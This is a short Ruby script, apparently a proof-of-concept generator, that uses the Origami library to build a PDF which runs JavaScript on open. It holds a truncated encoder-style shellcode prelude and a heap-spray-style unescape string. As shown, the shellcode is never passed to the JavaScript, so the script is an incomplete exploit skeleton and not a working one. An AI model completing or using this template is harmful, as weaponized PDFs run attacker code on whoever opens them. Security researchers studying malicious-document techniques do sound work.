require 'origami'
include Origami

pdf = PDF.new
# Hex-escaped FPU GetPC prelude (Shikata Ga Nai style), truncated.
shellcode = "\x2b\xc9\xb1\x1f\xbd\x0c\x36\xc5\x9b\xdb\xc5\xd9\x74\x24\xf4\x5a\x83\xea\xfc"
jscript = "var s = unescape('%u4141');"
exploit = Action::JavaScript.new(Stream.new(jscript))
pdf.onDocumentOpen(exploit)
pdf.save("poc.pdf")
